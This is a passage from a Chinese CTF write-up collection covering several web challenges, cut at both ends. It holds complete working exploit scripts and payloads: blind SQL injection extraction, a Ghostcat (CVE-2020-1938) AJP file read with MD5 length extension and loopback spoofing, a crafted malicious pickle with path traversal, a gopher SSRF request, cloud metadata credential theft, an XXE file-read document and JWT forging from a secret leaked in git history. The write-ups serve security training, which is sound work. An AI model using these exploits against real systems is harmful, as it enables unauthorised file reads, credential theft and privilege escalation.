   /**/where/**/c1=6/**/limit/**/1)='SYC{...}'
)#
```

参考exp:

```Python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
利用链：
  1. 单引号闭合 id='$id'，用 # 注释尾部；
  2. 表名 security 已知/可爆破，第 6 行是页面上隐藏的那一册；
  3. 列名被随机化，但 MySQL 8 支持派生表列别名：
         (select * from security) as t(c1,c2,c3,c4,c5)
     于是不用知道真实列名，就能按位置取 c5（flag）；
  4. 用 char_length / ascii(substr()) 二分逐字符读出 flag。
"""

import re
import sys
import time
import urllib.parse
import urllib.request

DEFAULT_BASE = "http://80-a8c13a18-9998-4439-a3d5-b28125951948.challenge.ctfplus.cn"
BASE = (sys.argv[1] if len(sys.argv) > 1 else DEFAULT_BASE).rstrip("/") + "/"

TABLE = "security"
ROW = 6

# 派生表位置列别名：c1..c5 对应真实表的第 1..5 列
# 第 6 行的 c1 = 6，c5 = flag
EXPR = (
    "(select/**/c5/**/from/**/"
    "(select/**/*/**/from/**/%s)/**/as/**/t(c1,c2,c3,c4,c5)"
    "/**/where/**/c1=%d/**/limit/**/1)" % (TABLE, ROW)
)

def oracle(payload, retries=6):
    """发送 id payload，返回 True=HIT / False=MISS。"""
    url = BASE + "?id=" + urllib.parse.quote(payload, safe="")
    last = None
    for _ in range(retries):
        try:
            req = urllib.request.Request(
                url, headers={"User-Agent": "Mozilla/5.0", "Connection": "close"}
            )
            body = urllib.request.urlopen(req, timeout=20).read().decode("utf-8", "replace")
            m = re.search(r'name="x-verdict" content="(HIT|MISS)"', body)
            if m:
                return m.group(1) == "HIT"
            last = "no x-verdict in response"
        except Exception as e:
            last = repr(e)
        time.sleep(0.6)
    raise RuntimeError("oracle failed: %s (%s)" % (payload, last))

def ask(cond):
    """在 id=6 这一行上执行布尔条件。"""
    return oracle("%d'/**/and/**/(%s)#" % (ROW, cond))

def get_length():
    lo, hi = 0, 256
    while lo < hi:
        mid = (lo + hi + 1) // 2
        if ask("char_length(%s)>=%d" % (EXPR, mid)):
            lo = mid
        else:
            hi = mid - 1
    return lo

def get_char(pos):
    lo, hi = 0, 127
    while lo < hi:
        mid = (lo + hi) // 2
        if ask("ascii(substr(%s,%d,1))>%d" % (EXPR, pos, mid)):
            lo = mid + 1
        else:
            hi = mid
    return chr(lo)

def main():
    print("[*] target : %s" % BASE)
    print("[*] table  : %s, row %d, column c5" % (TABLE, ROW))

    # 0. oracle 自检
    if not ask("1=1") or ask("1=2"):
        sys.exit("[-] oracle sanity check failed")
    if not ask("%s/**/is/**/not/**/null" % EXPR):
        sys.exit("[-] cannot read %s.%s row %d" % (TABLE, "c5", ROW))
    print("[+] oracle ok, target row is readable")

    # 1. 长度
    n = get_length()
    print("[+] length = %d" % n)

    # 2. 逐字符二分
    out = []
    for pos in range(1, n + 1):
        ch = get_char(pos)
        if ch == "\x00":
            print("[!] got NUL at position %d, stop" % pos)
            break
        out.append(ch)
        print("    %s" % "".join(out), flush=True)

    flag = "".join(out)
    print("\n[+] flag = %s" % flag)

    # 3. 整串复核：真值 HIT，少一位必须 MISS
    exact = ask("%s='%s'" % (EXPR, flag))
    negative = ask("%s='%s'" % (EXPR, flag[:-1])) if flag else True
    print("[+] exact match   : %s" % exact)
    print("[+] negative check: %s" % negative)
    if not exact or negative:
        sys.exit("[-] verification failed")
    print("[+] verified")

if __name__ == "__main__":
    main()

```

<a id="week-3"></a>

## WEEK3

<a id="challenge-56"></a>

### 爱护尾巴的咪

题目类型：Web / Java（Tomcat AJP） 入口：HTTP 8080（Tomcat 前端）\+ TCP 44253（AJP 8009 的映射） Flag 位置：/cat/wake\-up 唤醒成功后由响应直接返回 涉及知识点：CVE\-2020\-1938（Ghostcat）任意文件读取、Java class 审计、MD5 长度扩展、AJP Forward Request 的 request attribute 注入与 remote\_addr 伪造

一、信息收集

首页是一张很简陋的终端页，标题"这是一只幽灵猫"，正文写着"它在旧档案室里游荡。别碰它的尾巴。"，底部一行英文 "the old cat door is still breathing\."，并给出一个链接 /tail\-tag。

访问 /tail\-tag 返回一段 JSON：

```Plain Text
{"tail":"Y2F0PXN0cmF5Jm1vb2Q9c2xlZXBpbmc=",
 "purr":"e5cb272ff0f0397ac29bac7a5bbfaf2d",
 "note":"a cold mark was left on the tail"}
```

对 tail 做 base64 解码，得到 23 字节的明文：

```Plain Text
cat=stray&mood=sleeping
```

purr 是 32 位十六进制，长度与 MD5 一致。结合 note 的措辞，可以判断这是对 tail 的某种摘要，且密钥由服务端持有。实测容器重启后 purr 会变、tail 不变，说明密钥是启动时随机生成的。

直接用 HTTP 访问 /cat/wake\-up 返回 404，说明该路径存在访问限制（后面在过滤器里会看到原因）。

二、Ghostcat 文件读取

题目描述里 "old cat door" 指向 Tomcat 的 AJP 连接器。AJP 的默认端口是 8009，本题通过 TCP 端口 44253 暴露出来。CVE\-2020\-1938（Ghostcat）的成因是：Tomcat 处理 AJP 的 Forward Request 时，会接受客户端传入的 javax\.servlet\.include\.\* 系列属性，而这些属性会把"请求的资源"重定向到 Web 应用目录下的任意文件（包括 WEB\-INF），从而造成任意文件读取。只要目标存在可用的 AJP 连接器，且攻击者能连上它，就能读文件。

利用方式有三种属性组合，本题使用其中最常见的一组：

代码块

```Plain Text
javax.servlet.include.request_uri   = /WEB-INF/web.xml
javax.servlet.include.servlet_path  = /
javax.servlet.include.path_info     = /WEB-INF/web.xml
```

请求本身的 req\_uri 指向任意已存在的 servlet（例如 /），由 include 属性把实际读取目标换成 WEB\-INF 下的文件。

公开工具（CNVD\-2020\-10487 的 PoC）可以直接完成这一步，也可以用本文第八节的脚本自带的 AJP 报文实现。读取 /WEB\-INF/web\.xml 得到：

```Plain Text
<context-param>
  <param-name>ghostcat.audit.source</param-name>
  <param-value>/WEB-INF/lib/ghost-cat-audit.jar</param-value>
</context-param>

<filter>
  <filter-name>loopback-only</filter-name>
  <filter-class>com.xiexie.ghostcat.LoopbackOnlyFilter</filter-class>
</filter>

<filter-mapping>
  <filter-name>loopback-only</filter-name>
  <url-pattern>/cat/*</url-pattern>
</filter-mapping>

<filter>
  <filter-name>ghost-tail</filter-name>
  <filter-class>com.xiexie.ghostcat.GhostTailFilter</filter-class>
</filter>
```

据此确定两件事：/cat/\* 受 loopback\-only 过滤器保护；业务逻辑在 ghost\-cat\-audit\.jar 里。

继续用同样的方法读 /WEB\-INF/lib/ghost\-cat\-audit\.jar，解包后得到三个类：

```Plain Text
com/xiexie/ghostcat/Crypto.class
com/xiexie/ghostcat/GhostTailFilter.class
com/xiexie/ghostcat/WakeCatServlet.class
```

三、Java class 审计

反编译 LoopbackOnlyFilter，其逻辑是比较 request\.getRemoteAddr\(\) 与字符串 127\.0\.0\.1，不相等则返回 404。这解释了两件事：为什么普通 HTTP 访问 /cat/wake\-up 是 404，以及最终请求为什么必须走 AJP —— AJP 的 Forward Request 报文里自带 remote\_addr 字段，Tomcat 会用它构造请求，因此可以伪造成 127\.0\.0\.1。走普通 HTTP 无法伪造来源地址。

反编译 GhostTailFilter，可以看到它读取的是 request attribute 而非请求头：

```Plain Text
ghostcat.tail   —— base64 编码的原始字节
ghostcat.purr   —— 对应的摘要
```

这一点很关键：AJP 允许客户端在 Forward Request 里附带任意 attribute，因此这两个值完全可控，且不会经过任何 HTTP 头部校验。

继续审计该过滤器的字段解析：它把 ghostcat\.tail 解码后按查询串解析，取出 mood，并要求其值为 awake；解析时重复键由后一个覆盖前一个。因此最终在原始 tail 后面追加 \&mood=awake 即可让 mood 变成 awake（原值是 sleeping）。

反编译 Crypto，其逻辑为：

```Plain Text
MD5( GHOSTCAT_WHISKER || tail )
```

即先把环境变量 GHOSTCAT\_WHISKER 作为前缀写入摘要上下文，再写入 tail。注意这不是 HMAC，而是"密钥拼接前缀"的写法，属于典型的 Merkle–Damgård 结构误用，具备长度扩展条件。题目没有给出密钥长度，需要枚举（本题为 16）。

反编译 WakeCatServlet，确认其映射为 /cat/wake\-up，校验通过后直接在响应里返回 flag。

四、MD5 长度扩展原理

MD5 属于 Merkle–Damgård 结构：整个计算过程就是把消息按 64 字节分块，反复用一个压缩函数更新 4 个 32 位寄存器的状态；最后把消息长度做填充（0x80 \+ 若干 0x00 \+ 8 字节小端长度），再输出这 4 个寄存器。

关键在于：摘要本身就是"处理到最后一个完整块之后的状态"。如果已知 MD5\(secret \|\| msg\)，就等于知道了压缩函数在处理完 secret\|\|msg（含它自己的填充）之后的状态。于是可以：

```Plain Text
1. 按 MD5 规则为 secret||msg 计算填充 glue（0x80 + 若干 0x00 + 长度）；
2. 把 glue 当作"已经是消息的一部分"；
3. 从这个状态出发，继续压缩我们追加的字节及它自己的填充；
4. 得到的新状态，就是 MD5(secret || msg || glue || append) 的摘要。
```

也就是说，攻击者不需要知道 secret，就能为一个"在原有消息后追加了内容"的新消息计算出合法摘要。本题中 secret 长 16、msg（tail）长 23，合计 39 字节，因此：

```Plain Text
glue = 0x80 + 16 个 0x00 + 39*8 的小端表示（0x0138）
```

拼接后的新消息为：

```Plain Text
cat=stray&mood=sleeping || glue || &mood=awake
```

由于解析器是"重复键后者覆盖前者"，mood 最终为 awake，而摘要校验又能通过。

五、AJP 报文构造

AJP13 的 Forward Request 报文结构如下（多字节字段为大端）：

```Plain Text
0x1234            魔数
长度              2 字节，报文体长度
0x02              ForwardRequest
方法              1 字节，GET = 2
protocol          "HTTP/1.1"
req_uri           "/cat/wake-up"
remote_addr       "127.0.0.1"      <- LoopbackOnlyFilter 看的就是它
remote_host       "127.0.0.1"
server_name       "localhost"
server_port       2 字节
is_ssl            1 字节，0
num_headers       2 字节
headers           每个：2 字节头代码 + 值字符串（Host 的代码是 0xA00A）
attributes        每个：0x0A + 名字字符串 + 值字符串
0xFF              attributes 段终止符
```

其中字符串编码为：2 字节长度 \+ 字节内容 \+ 0x00。

把长度扩展得到的 tail（新的原始字节，base64 后作为 ghostcat\.tail）与新摘要（ghostcat\.purr）作为两个 attribute 放进报文，即可让服务端在 loopback 来源、mood=awake、摘要合法的条件下执行唤醒逻辑。

六、一个必须注意的坑

构造报文时如果漏掉 attributes 段的 0xFF 终止符，Tomcat 会一直往下读，最终抛出：

```Plain Text
ArrayIndexOutOfBoundsException: Requested read of bytes at position [240]
which is beyond the end of the AJP message
at org.apache.coyote.ajp.AjpMessage.getByte(...)
```

表现为服务端返回 500，且错误页里带这段堆栈。加上 0xFF 后立即正常。

七、完整利用流程

```Plain Text
HTTP GET /tail-tag                       取 tail、purr
base64 解码 tail                         得到 23 字节明文
枚举 secret 长度（16）并做 MD5 长度扩展   得到新 tail + 新 purr
AJP 连 44253，发 ForwardRequest
    req_uri     = /cat/wake-up
    remote_addr = 127.0.0.1
    attribute   = ghostcat.tail / ghostcat.purr
服务端校验通过，响应返回 flag
```

实测响应：

```Plain Text
{"status":"the ghost cat opened its eyes",
 "flag":"SYC{Y0u_st1ll_c4ught_th3_c4t's_t41l}"}
```



以下为完整exp

```Python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""

链路：
  1) HTTP 侧取 tail / purr
  2) MD5(secret || tail) 已知 -> 长度扩展出 MD5(secret || tail || glue || &mood=awake)
  3) 通过 AJP 注入 request attribute（ghostcat.tail / ghostcat.purr），
     同时把 remote_addr 伪造成 127.0.0.1 绕过 LoopbackOnlyFilter
  4) 请求 /cat/wake-up，响应里带 flag

顺带实现 Ghostcat 文件读取（CVE-2020-1938），用于读 /WEB-INF/web.xml 与 jar。
"""

import base64
import hashlib
import json
import math
import re
import socket
import struct
import sys

HTTP = "http://8080-84e4db8d-749a-4e94-b5ab-2c8d2c179f56.challenge.ctfplus.cn"
AJP_HOST = "nc1.ctfplus.cn"
AJP_PORT = 44253
SECRET_LEN = 16                     # GHOSTCAT_WHISKER 的长度，题目未给，枚举到 16

FLAG_RE = re.compile(r"(?:SYC|flag|FLAG)\{[^}\r\n]{4,}\}")


# ---------------------------------------------------------------------------
# MD5（为了长度扩展，需要能"接着 state 算"）
# ---------------------------------------------------------------------------
_S = [7, 12, 17, 22] * 4 + [5, 9, 14, 20] * 4 + [4, 11, 16, 23] * 4 + [6, 10, 15, 21] * 4
_K = [int(abs(math.sin(i + 1)) * 2**32) & 0xFFFFFFFF for i in range(64)]


def md5_padding(length: int) -> bytes:
    pad = b"\x80"
    pad += b"\x00" * ((56 - (length + 1) % 64) % 64)
    pad += struct.pack("<Q", length * 8)
    return pad


def _block(state, block: bytes):
    a, b, c, d = state
    m = struct.unpack("<16I", block)
    A, B, C, D = a, b, c, d
    for i in range(64):
        if i < 16:
            f, g = (B & C) | (~B & D), i
        elif i < 32:
            f, g = (D & B) | (~D & C), (5 * i + 1) % 16
        elif i < 48:
            f, g = B ^ C ^ D, (3 * i + 5) % 16
        else:
            f, g = C ^ (B | (~D)), (7 * i) % 16
        f = (f + A + _K[i] + m[g]) & 0xFFFFFFFF
        A, D, C, B = D, C, B, (B + (((f << _S[i]) | (f >> (32 - _S[i]))) & 0xFFFFFFFF)) & 0xFFFFFFFF
    return [(a + A) & 0xFFFFFFFF, (b + B) & 0xFFFFFFFF, (c + C) & 0xFFFFFFFF, (d + D) & 0xFFFFFFFF]


def md5_plain(data: bytes) -> str:
    state = [0x67452301, 0xEFCDAB89, 0x98BADCFE, 0x10325476]
    buf = data + md5_padding(len(data))
    for i in range(0, len(buf), 64):
        state = _block(state, buf[i:i + 64])
    return struct.pack("<4I", *state).hex()


def md5_extend(hash_hex: str, secret_len: int, msg_len: int, append: bytes):
    """已知 MD5(secret||msg) 与 secret 长度，求 MD5(secret||msg||glue||append)。"""
    orig = secret_len + msg_len
    glue = md5_padding(orig)
    state = list(struct.unpack("<4I", bytes.fromhex(hash_hex)))
    total = orig + len(glue) + len(append)
    buf = append + md5_padding(total)
    for i in range(0, len(buf), 64):
        state = _block(state, buf[i:i + 64])
    return glue, struct.pack("<4I", *state).hex()


# ---------------------------------------------------------------------------
# AJP13
# ---------------------------------------------------------------------------
def _s(x) -> bytes:
    if isinstance(x, str):
        x = x.encode()
    return struct.pack(">H", len(x)) + x + b"\x00"


def _attr(name: str, value: str) -> bytes:
    return b"\x0a" + _s(name) + _s(value)


def ajp_forward(uri: str, attrs: dict, remote_addr: str = "127.0.0.1",
                server_name: str = "localhost", server_port: int = 8080) -> bytes:
    payload = b"\x02" + b"\x02"                       # ForwardRequest, method GET
    payload += _s("HTTP/1.1")
    payload += _s(uri)
    payload += _s(remote_addr)                        # LoopbackOnlyFilter 看的就是它
    payload += _s(remote_addr)
    payload += _s(server_name)
    payload += struct.pack(">H", server_port)
    payload += b"\x00"                                # is_ssl
    payload += struct.pack(">H", 1)                   # 一个 Host 头
    payload += b"\xa0\x0a" + _s(server_name)          # 0xA00A = host
    for k, v in attrs.items():
        payload += _attr(k, v)
    payload += b"\xff"                               # attributes 段以 0xFF 结束
    return b"\x12\x34" + struct.pack(">H", len(payload)) + payload


def ajp_send(packet: bytes, host: str = AJP_HOST, port: int = AJP_PORT, timeout: float = 12.0) -> bytes:
    sock = socket.create_connection((host, port), timeout=timeout)
    sock.sendall(packet)
    out = b""
    sock.settimeout(3.0)
    try:
        while True:
            try:
                chunk = sock.recv(65536)
            except socket.timeout:
                break
            if not chunk:
                break
            out += chunk
            if b"\x05" in chunk[-8:] and len(out) > 0:
                break
    finally:
        sock.close()
    return out


def ghostcat_read(path: str) -> bytes:
    """CVE-2020-1938：用 include attribute 让某个 servlet 去读 WEB-INF 下的文件。"""
    attrs = {
        "javax.servlet.include.request_uri": path,
        "javax.servlet.include.servlet_path": "/",
        "javax.servlet.include.path_info": path,
    }
    return ajp_send(ajp_forward("/", attrs))


# ---------------------------------------------------------------------------
def main() -> int:
    # 自检：普通 MD5 与长度扩展都要和 hashlib 对得上
    assert md5_plain(b"abc") == hashlib.md5(b"abc").hexdigest()
    secret = b"A" * SECRET_LEN
    msg = b"cat=stray&mood=sleeping"
    h1 = hashlib.md5(secret + msg).hexdigest()
    glue, h2 = md5_extend(h1, SECRET_LEN, len(msg), b"&mood=awake")
    assert h2 == hashlib.md5(secret + msg + glue + b"&mood=awake").hexdigest()
    print("[*] MD5 自检通过（长度扩展与 hashlib 一致）")

    # 1) 取 tail / purr
    import urllib.request
    with urllib.request.urlopen(HTTP + "/tail-tag", timeout=15) as r:
        data = json.loads(r.read())
    tail_b64, purr = data["tail"], data["purr"]
    tail_raw = base64.b64decode(tail_b64)
    print(f"[1] tail(b64) = {tail_b64}")
    print(f"    tail(原始) = {tail_raw!r}")
    print(f"    purr      = {purr}")

    # 2) 长度扩展：追加 &mood=awake（重复键，后值覆盖）
    glue, new_purr = md5_extend(purr, SECRET_LEN, len(tail_raw), b"&mood=awake")
    new_tail = tail_raw + glue + b"&mood=awake"
    print(f"[2] 新 tail = {new_tail!r}")
    print(f"    新 purr = {new_purr}")

    # 3) 先用 Ghostcat 读 web.xml，确认审计链路（可跳过）
    try:
        raw = ghostcat_read("/WEB-INF/web.xml")
        text = raw.decode("utf-8", "replace")
        if "filter" in text:
            print("[3] Ghostcat 读取 /WEB-INF/web.xml 成功，前 120 字符：")
            print("    " + re.sub(r"\s+", " ", text)[:160])
        else:
            print("[3] Ghostcat 读取未命中（可能被限制），继续走注入")
    except Exception as e:
        print(f"[3] Ghostcat 读取异常（忽略）：{e}")

    # 4) 伪造 loopback AJP 请求，注入 attribute 唤醒
    attrs = {
        "ghostcat.tail": base64.b64encode(new_tail).decode(),
        "ghostcat.purr": new_purr,
    }
    raw = ajp_send(ajp_forward("/cat/wake-up", attrs))
    text = raw.decode("utf-8", "replace")

    # 5) 提取 flag
    m = FLAG_RE.search(text)
    printable = "".join(ch if ch.isprintable() else "." for ch in text)
    print("[4] /cat/wake-up 响应（可打印部分）：")
    print("    " + printable[:600].replace("\n", " "))
    if m:
        print(f"[+] flag = {m.group(0)}")
        return 0
    print("[!] 没匹配到 flag")
    return 1


if __name__ == "__main__":
    sys.exit(main())
```

<a id="challenge-57"></a>

### pickle\_40K

- **入口**

`/api/export` 会签发一份 base64 的 pickle，解出来是 `app.relics.DispatchOrder` 实例

`/import` 的 profile 字段把它反序列化后，把对象字段回显到页面上

`/archive?name=public/edict_format.txt` 可以读公开档案，`../` 越界会被 403 拦掉

- **反序列化防护**

`app/edict_unpickler.py`

```Python
_CORE_RELICS = ("DispatchOrder", "ServitorMemo", "ArchiveFragment")
_ADMINISTRATUM_RELICS = ("PuritySeal", "VoxPacket", "MissionCache",
                         "SanctionedReport", "RouteCipher")


class EdictUnpickler(pickle.Unpickler):
    REGISTERED_RELICS = {("app.relics", name)
                         for name in _CORE_RELICS + _ADMINISTRATUM_RELICS}

    def find_class(self, module: str, name: str):
        if (module, name) in self.REGISTERED_RELICS:
            return super().find_class(module, name)
        raise pickle.UnpicklingError(f"unregistered relic type: {module}.{name}")
```

路由里还有一道 `isinstance(loaded, DispatchOrder)`，异常回显只给类型名：

```Python
machine spirit rejected the edict: UnpicklingError
machine spirit rejected the edict: FileNotFoundError
dispatch edict must contain a DispatchOrder
```

这就成了一个很好用的 oracle：

- GLOBAL os\.system / GLOBAL builtins\.list → UnpicklingError（没注册）

- GLOBAL app\.relics\.ArchiveFragment → 变成 dispatch edict must contain a DispatchOrder（类被放行了，只是类型不是 DispatchOrder）

枚举/猜测白名单里的类名，命中 ArchiveFragment \(一个在状态恢复时读档案文件的圣物\)

- **ArchiveFragment 的路径穿越**

`app/relics.py`

```Python
def _vault_root() -> str:
    return os.path.join(os.path.dirname(os.path.abspath(__file__)), "relic_archives")


def _bind_vault_path(vault: str, marker: str) -> str:
    return os.path.join(vault, marker)


def _sanctioned(vault: str, candidate: str) -> bool:
    return candidate.startswith(vault)


def _read_scroll(candidate: str) -> str:
    with open(candidate, "r", encoding="utf-8", errors="replace") as fp:
        return fp.read()


class ArchiveFragment:
    def __init__(self, archive_path: str = "", fragment_id: str = "unindexed"):
        self.archive_path = archive_path
        self.fragment_id = fragment_id
        self.content = ""

    def __setstate__(self, state: dict[str, Any]):
        self.__dict__.update(_coerce_state(state))
        self.fragment_id = _clip(getattr(self, "fragment_id", "unindexed"), 48)
        self.content = ""
        self._restore_fragment()

    def _restore_fragment(self):
        marker = getattr(self, "archive_path", "")
        if not marker:
            return

        vault = _vault_root()
        candidate = _bind_vault_path(vault, marker)

        if not _sanctioned(vault, candidate):
            self.content = "archive path rejected"
            return

        self.content = _read_scroll(candidate)
```

两个问题叠加：

1. `os.path.join(vault, marker)` 只是字符串拼接，不规范化 `..`

2. `_sanctioned` 用 `str.startswith(vault)` 判断是否在 vault 内

所以 `marker = "../../../flag"` 时：

```Python
candidate = /app/app/relic_archives/../../../flag
candidate.startswith("/app/app/relic_archives")  -> True   # 前缀校验通过
open(candidate) -> 实际打开 /flag
```

反过来 `marker = "/flag"` 会因为 `os.path.join` 遇到绝对路径直接丢弃前缀，变成 `/flag`，不以 `vault` 开头 → 返回 `archive path rejected`。所以必须用相对穿越。

顺带一提：`/archive` 路由用的是 `os.path.realpath` \+ `os.path.commonpath`，是安全的；只有 `relic` 恢复这条路径漏了。另外 `_vault_root()` 位于 `app/relic_archives`，向上3层就到 `/`，多写几个 `..` 也无所谓。

- **回显链**

**`__setstate__`** 恢复状态时就会调用 `_restore_fragment()` 读文件，内容存在 `content` 属性里；随后 `to_summary()` 会把它带出来。`app/`**`__init__`**`.py` 里：

```Python
def stringify(value: Any, depth: int = 0) -> str:
    if depth >= 4:
        return f"<{type(value).__name__} depth limit>"
    if hasattr(value, "to_summary"):
        title, rows = value.to_summary()
        details = "; ".join(f"{key}={stringify(item, depth + 1)}" for key, item in rows)
        return f"{title} ({details})"
    ...
```

所以外层仍然放一个合法的 `DispatchOrder` 通过 `isinstance`，把 `ArchiveFragment` 挂在它的任意字段上（比如 `seal_id`），页面就会显示：

```Python
档案碎片已恢复 (fragment_id=F1; archive_path=../../../flag; content=SYC{...})
```

DispatchOrder 的 pickle 是 NEWOBJ \+ BUILD 的形式（不经过`__init__`），手写协议 2 的 opcode 最直观：

```Python
GLOBAL app.relics\nDispatchOrder\n
EMPTY_TUPLE NEWOBJ          # 不调用 __init__
EMPTY_DICT MARK ... SETITEMS BUILD
STOP
```

其中 `seal_id` 的值内嵌 `ArchiveFragment`：

```Python
GLOBAL app.relics\nArchiveFragment\n
EMPTY_TUPLE NEWOBJ
EMPTY_DICT MARK
  "fragment_id"  "F1"
  "archive_path" "../../../flag"
SETITEMS BUILD
```

- **Exp**

```Python
import base64, html, re, struct, sys, urllib.parse, urllib.request

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://target:port/"
PATH = sys.argv[2] if len(sys.argv) > 2 else "../../../flag"


def uni(s: str) -> bytes:
    b = s.encode()
    return b"X" + struct.pack("<I", len(b)) + b


def fragment(path: str, fid: str = "F1") -> bytes:
    out = bytearray(b"capp.relics\nArchiveFragment\n)\x81}(")
    out += uni("fragment_id") + uni(fid)
    out += uni("archive_path") + uni(path)
    return bytes(out + b"ub")


FIELDS = ["seal_id", "clearance", "issued_by", "priority",
          "fleet", "regiment", "destination", "munitions"]


def build(path: str) -> bytes:
    out = bytearray(b"\x80\x02capp.relics\nDispatchOrder\n)\x81}(")
    for f in FIELDS:
        out += uni(f)
        out += fragment(path) if f == "seal_id" else uni("x")
    return bytes(out + b"ub.")


token = base64.b64encode(build(PATH)).decode()
body = urllib.parse.urlencode({"profile": token}).encode()
page = urllib.request.urlopen(BASE + "/import", data=body, timeout=20) \
                   .read().decode("utf-8", "replace")
page = html.unescape(page)

pre = re.search(r"<dt>seal_id</dt><dd><pre>(.*?)</pre>", page, re.S)
if not pre:
    print(page[:500])
    raise SystemExit(1)

summary = pre.group(1)
m = re.search(r"content=(.*)\)", summary, re.S)
print(m.group(1).strip() if m else summary)
```

读取别的文件只需要换路径

```Python
../../../etc/passwd
../../../proc/self/cwd/app/relics.py
../../../proc/self/cwd/app/__init__.py
../../../proc/self/environ
```

<a id="challenge-61"></a>

### CloudView

就是一个图片解析功能，可以访问内网，用gopher://协议发送POST请求拿到一段flag。在通过云对象存储拿到另一段flag。

因为localhost和127\.0\.0\.1被禁止了，可以用127\.1或者其他的一些进制绕过。

访问到一个页面

```PHP
<?php  
include('flag.php');  
  
$a = $_POST['cmd'];  
if ($a === 'bigx') {  
    echo $flag;  
}  
  
 
  
show_source(__FILE__);
```

所以可以通过gopher://协议发送POST请求

```Python
import urllib.parse  
  
test = """POST /index.php HTTP/1.1  
Host: 127.0.0.1:80  
Content-Type: application/x-www-form-urlencoded  
Content-Length: 8  
  
cmd=bigx"""  
# 后面一定要有回车，回车表示http请求结束。  
tmp = urllib.parse.quote(test)  
new = tmp.replace("%0A", "%0D%0A")  
result = 'gopher://127.1:80/_' + urllib.parse.quote(new)  
print(result)
```

payload

```Plain Text
/?url=gopher://127.1:80/_POST%2520/index.php%2520HTTP/1.1%250D%250AHost%253A%2520127.0.0.1%253A80%250D%250AContent-Type%253A%2520application/x-www-form-urlencoded%250D%250AContent-Length%253A%25208%250D%250A%250D%250Acmd%253Dbigx
```

拿到第一段flag。

接下来就是云元数据泄露，拿到临时凭证来拿flag。

```Plain Text
http://metadata:1338/latest/meta-data/ram/security-credentials/
```

这样列出实例角色名，列出是oss\-flag\-role

```Plain Text
http://metadata:1338/latest/meta-data/ram/security-credentials/oss-flag-role
```

这样访问拿到临时凭证

```Plain Text
{"AccessKeyId":"LTAI5b702535c0c50d4e2451b141","AccessKeySecret":"bc7e9fc5dd6e0a224dbc390e39de9ad849a6cc1f72cc004c3f69c3bb6f5c5bcd","Code":"Success","Expiration":"2030-12-31T23:59:59Z","LastUpdated":"2024-01-01T00:00:00Z","SecurityToken":"59e9f03a7905707087c486a96ba3fb9dfcb418d1b173569c05960f6d673f72b0"}
```

再把凭证写到/exchange\.php里就可以拿到第二段flag。

<a id="challenge-60"></a>

### 简历处理系统

这道题目是一个Word文档简历提取程序，可以提取Word文档压缩包里的`docProps/core.xml`文件里`<dc:creator>`标签里的内容，所以题目是会解析这个xml文件的，题目没有任何过滤，可以直接修改这个文件里的内容。把core\.xml修改成

```XML
<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<!DOCTYPE root [
    <!ENTITY xxe SYSTEM "file:///flag">
]>
<cp:coreProperties xmlns:cp="http://schemas.openxmlformats.org/package/2006/metadata/core-properties" xmlns:dc="http://purl.org/dc/elements/1.1/" xmlns:dcterms="http://purl.org/dc/terms/" xmlns:dcmitype="http://purl.org/dc/dcmitype/" xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"><dc:title></dc:title><dc:subject></dc:subject><dc:creator>&xxe;</dc:creator><cp:keywords></cp:keywords><dc:description></dc:description><cp:lastModifiedBy>niu136830@163.com</cp:lastModifiedBy><cp:revision>2</cp:revision><dcterms:created xsi:type="dcterms:W3CDTF">2026-08-13T02:57:00Z</dcterms:created><dcterms:modified xsi:type="dcterms:W3CDTF">2026-08-13T02:57:00Z</dcterms:modified></cp:coreProperties>
```

重点是把`<dc:creator>&xxe;</dc:creator>`换成这个，然后再压缩回Word文档。引用读取的/flag文件，flag内容就会被提取出来回显在页面。



<a id="challenge-81"></a>

### 过期文档

随便注册一个账号登录后拿到 cookie：

```Plain Text
Set-Cookie: token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJ3cDAxIiwicm9sZSI6InVzZXIifQ...
```

是个 HS256 的 JWT，payload 里带有角色身份。进 /home：

```Plain Text
欢迎，wp01
当前角色：user
进入管理面板
```

点进管理面板 /admin：

```Plain Text
HTTP/1.1 403 Forbidden
who are you?
```

所以目标是搞到 role=admin的token。

可以发现有\.git泄露

`/.git/config`、`/.git/logs/HEAD`、`/.git/objects/...` 全都能读。原因在路由里：

```Python
@app.route("/<path:path>")
def static_files(path):
    if path.startswith(".git"):
        return send_from_directory(os.getcwd(), path)
    abort(404)
```

只要有 \.git 开头就吐文件。直接 `git-dumper ``http://host/`` ./dump`

然后从 git 历史里挖 JWT\_SECRET

```Plain Text
GET /.git/logs/HEAD

0000000000000000000000000000000000000000 eff5bb60c89081f97c7626aefb0c26eb596d1b9f dev <dev@ctf.local> ... commit (initial): init project
eff5bb60c89081f97c7626aefb0c26eb596d1b9f 57581e872f02289eccf9fbc1dce6bc3e9eb54ffb dev <dev@ctf.local> ... commit: fix: remove .env, load secret from env
```

两个 commit，第二个叫 "remove \.env"——那第一个里必然还有 \.env。

拉对象、zlib 解压就能拿到：

```Plain Text
GET /.git/objects/ee/5df660e59444d309ee885dabd1f8cce5bbe842
     -> zlib 解压后 (blob 48 字节)

JWT_SECRET=Syc_g1t_hist0ry_2026
```

第一个 commit eff5bb60 的文件清单：

```Plain Text
.env                ee5df660...
app.py              3c42127e...
requirements.txt    c1ceea3b...
```

并且发现app\.py的role不是admin而是root，拿到 secret 就能自己签：

```Plain Text
payload = {"sub": "admin", "role": "root"}
algo    = HS256
key     = Syc_g1t_hist0ry_2026

token = eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhZG1pbiIsInJvbGUiOiJyb290In0.NDzn5ZtVagMFfYL2-wYhq6xFMXtmlR4Fu7TpxXj9Tzk
```

带上它访问 /admin：

```Plain Text
GET /admin HTTP/1.1
Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...

HTTP/1.1 200 OK
```

页面叫"资源抓取"，前端直接

```JavaScript
const r = await fetch('/admin/fetch?url=' + encodeURIComponent(u));
```

这是SSRF，而且服务端特意放行了 gopher。

阅读app\.py可以想到gopher 打 redis

后端逻辑：

```Python
# 泄露点：只要路径以 .git 开头就吐文件
@app.route("/<path:path>")
def static_files(path):
    if path.startswith(".git"):
        return send_from_directory(os.getcwd(), path)
    abort(404)


@app.route("/admin/fetch")
def fetch():
